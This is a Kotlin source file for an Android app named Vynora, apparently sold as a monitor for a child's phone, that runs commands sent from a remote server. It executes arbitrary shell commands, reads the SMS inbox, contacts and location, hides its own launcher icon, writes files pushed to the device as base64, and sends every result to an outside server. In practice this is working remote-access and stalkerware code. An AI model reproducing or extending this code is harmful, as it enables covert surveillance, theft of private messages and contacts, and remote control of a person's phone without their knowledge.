package com.vynora.monitor

import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Environment
import android.util.Base64
import android.util.Log
import okhttp3.Call
import okhttp3.Callback
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import okhttp3.Response
import org.json.JSONObject
import java.io.BufferedReader
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

object CommandExecutor {
    private const val TAG = "VYNORA_CMD"
    private val API_BASE = "https://vynora-shadow.vercel.app"
    
    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    fun execute(context: Context, deviceId: String, action: String, payload: JSONObject) {
        Thread {
            val resultOutput = when (action) {
                "shell" -> {
                    val cmd = payload.optString("command").trim()
                    when {
                        cmd == "get_sms" -> readSms(context)
                        cmd == "get_contacts" -> readContacts(context)
                        cmd == "get_battery" -> getBatteryLevel(context)
                        cmd == "get_location" -> getLocation(context)
                        cmd == "hide_app" -> hideApp(context)
                        cmd == "show_app" -> showApp(context)
                        cmd.startsWith("open ") -> openApp(context, cmd.replace("open ", ""))
                        else -> runShellCommand(cmd)
                    }
                }
                "transfer_file" -> saveFile(payload.optString("filename"), payload.optString("data"))
                else -> "Error: Perintah tidak dikenali"
            }
            sendResultToServer(deviceId, resultOutput)
        }.start()
    }

    private fun runShellCommand(command: String): String {
        val output = StringBuilder()
        try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", command))
            val reader = BufferedReader(InputStreamReader(process.inputStream))
            val errorReader = BufferedReader(InputStreamReader(process.errorStream))
            
            var line: String?
            while (reader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            while (errorReader.readLine().also { line = it } != null) { output.append(line).append("\n") }
            process.waitFor()
            return if (output.isEmpty()) "Perintah dieksekusi (tanpa output)." else output.toString()
        } catch (e: Exception) {
            return "Error Eksekusi: ${e.message}"
        }
    }

    // --- FITUR NATIVE BARU ---

    private fun getBatteryLevel(context: Context): String {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        return "Baterai: $level%"
    }

    private fun getLocation(context: Context): String {
        try {
            val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            // Coba ambil dari GPS, lalu Network
            val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) 
                   ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            return if (loc != null) {
                "Lokasi Terakhir:\nLatitude: ${loc.latitude}\nLongitude: ${loc.longitude}\nAkurasi: ${loc.accuracy} meter"
            } else {
                "Lokasi tidak ditemukan. Pastikan GPS aktif dan izin diberikan."
            }
        } catch (e: SecurityException) {
            return "Error: Izin lokasi ditolak."
        }
    }

    private fun openApp(context: Context, packageName: String): String {
        return try {
            val intent = context.packageManager.getLaunchIntentForPackage(packageName.trim())
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                context.startActivity(intent)
                "Berhasil membuka aplikasi: $packageName"
            } else {
                "Gagal: Aplikasi $packageName tidak terpasang di HP anak."
            }
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun hideApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, MainActivity::class.java)
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP // Jangan matikan service yang sedang berjalan
            )
            "Aplikasi Vynora berhasil disembunyikan dari layar HP anak."
        } catch (e: Exception) {
            "Gagal menyembunyikan: ${e.message}"
        }
    }

    private fun showApp(context: Context): String {
        return try {
            val componentName = ComponentName(context, MainActivity::class.java)
            context.packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            "Aplikasi Vynora berhasil dimunculkan kembali."
        } catch (e: Exception) {
            "Gagal memunculkan: ${e.message}"
        }
    }

    // --- FITUR NATIVE LAMA ---
    private fun readSms(context: Context): String {
        val sb = StringBuilder()
        val resolver = context.contentResolver
        val cursor = resolver.query(android.net.Uri.parse("content://sms/inbox"), null, null, null, "date DESC LIMIT 10")
        cursor?.use {
            if (it.moveToFirst()) {
                val addressIdx = it.getColumnIndex("address")
                val bodyIdx = it.getColumnIndex("body")
                do {
                    sb.append("Dari: ${it.getString(addressIdx) ?: "Unknown"}\nPesan: ${it.getString(bodyIdx) ?: ""}\n-------------------\n")
                } while (it.moveToNext())
            } else return "Tidak ada SMS ditemukan."
        }
        return if (sb.isEmpty()) "Gagal membaca SMS (Izin ditolak?)" else sb.toString()
    }

    private fun readContacts(context: Context): String {
        val sb = StringBuilder()
        val cursor = context.contentResolver.query(android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
        cursor?.use {
            if (it.moveToFirst()) {
                val nameIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numberIdx = it.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
                var count = 0
                do {
                    if (count >= 20) break
                    sb.append("${it.getString(nameIdx)} : ${it.getString(numberIdx)}\n")
                    count++
                } while (it.moveToNext())
            } else return "Tidak ada kontak ditemukan."
        }
        return if (sb.isEmpty()) "Gagal membaca kontak (Izin ditolak?)" else sb.toString()
    }

    private fun saveFile(filename: String, base64Data: String): String {
        return try {
            val decodedBytes = Base64.decode(base64Data, Base64.DEFAULT)
            val vynoraDir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), "Vynora")
            if (!vynoraDir.exists()) vynoraDir.mkdirs()
            val file = File(vynoraDir, filename)
            val fos = FileOutputStream(file)
            fos.write(decodedBytes)
            fos.close()
            "File berhasil disimpan di: ${file.absolutePath}"
        } catch (e: Exception) {
            "Gagal menyimpan file: ${e.message}"
        }
    }

    private fun sendResultToServer(deviceId: String, output: String) {
        val json = JSONObject().apply {
            put("device_id", deviceId)
            put("status", if (output.startsWith("Error") || output.startsWith("Gagal")) "error" else "success")
            put("output", output)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$API_BASE/api/terminal/return").post(body).build()
        
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }
}
